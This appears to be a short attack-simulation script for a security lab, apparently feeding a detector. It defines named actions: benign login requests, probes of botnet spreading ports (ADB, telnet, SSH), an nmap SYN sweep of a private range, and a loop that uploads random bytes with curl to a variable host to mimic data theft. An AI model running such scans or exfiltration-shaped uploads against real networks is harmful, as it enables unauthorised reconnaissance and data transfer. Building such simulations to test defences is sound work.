# SPDX-License-Identifier: LicenseRef-HookProbe-HRL-1.0
# spreading on the ports botnets use, and a theft in six pieces (1 minute)
a benign      "for i in \$(seq 8); do curl -s -o /dev/null http://10.99.0.30/login.php; sleep 5; done"
a spread-adb-fast "python3 -I /l/act.py touch 5555 1"
a spread-telnet-fast "python3 -I /l/act.py touch 23 1"
a spread-ssh-fast "python3 -I /l/act.py touch 22 1"
a adb-sweep-all "nmap -n -Pn -sS --max-retries 0 -p 5555 10.99.0.2-99"
a steal-telegram-shape "for i in \$(seq 6); do head -c 8000000 /dev/urandom | curl -s -T - http://$W/up; sleep 5; done"
